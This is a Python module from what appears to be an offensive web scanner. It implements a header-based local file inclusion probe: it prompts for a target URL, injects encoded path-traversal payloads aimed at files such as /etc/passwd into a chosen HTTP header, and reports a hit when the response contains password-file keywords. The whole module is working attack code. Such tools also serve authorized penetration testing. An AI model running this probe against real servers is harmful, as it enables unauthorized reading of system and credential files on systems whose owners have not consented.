from __future__ import annotations

from .banner import show_banner
from .colour_design_system import C, color, pause, _err, _hit, _warn
from .detection_engine import _detect
from .http_engine import _header_inject, _session
from .input_helpers import _ask
from .optional_deps import HAVE_REQ
from .path_library import PATHS
from .payload_generators import _gen_traversal


def action_header_scan():
    """LFI via injectable HTTP headers (Referer, X-Forwarded-For, etc.)."""
    show_banner()
    print(color("  ┌─ HEADER-BASED LFI PROBE", C.YELLOW + C.BOLD))
    print()
    if not HAVE_REQ:
        _err("pip install requests"); pause(); return
    url = _ask("Target URL", "http://target.com/page.php")
    if not url:
        _err("No URL."); pause(); return
    hdr  = _ask("Header name", "X-Original-URL")
    path = _ask("File path", "/etc/passwd")
    session  = _session()
    payloads = _gen_traversal(path, 8, ["plain", "url", "double", "unicode"])
    kw = next((p[2] for p in PATHS if p[0] == path and p[2]), "root:x:")
    found = False
    for pl, variant in payloads:
        resp = _header_inject(session, url, hdr, pl)
        confirmed, sev, conf, mkw, snip = _detect(resp, kw, 0)
        if confirmed:
            print(color("  ███  HEADER LFI SIGNAL  ███", C.RED + C.BOLD))
            _hit("Header", hdr, C.CYAN)
            _hit("Variant", variant)
            _hit("Payload", pl[:60])
            _hit("Keyword", mkw, C.GREEN)
            found = True
            break
    if not found:
        _warn("No header-based LFI signal for this path.")
    pause()
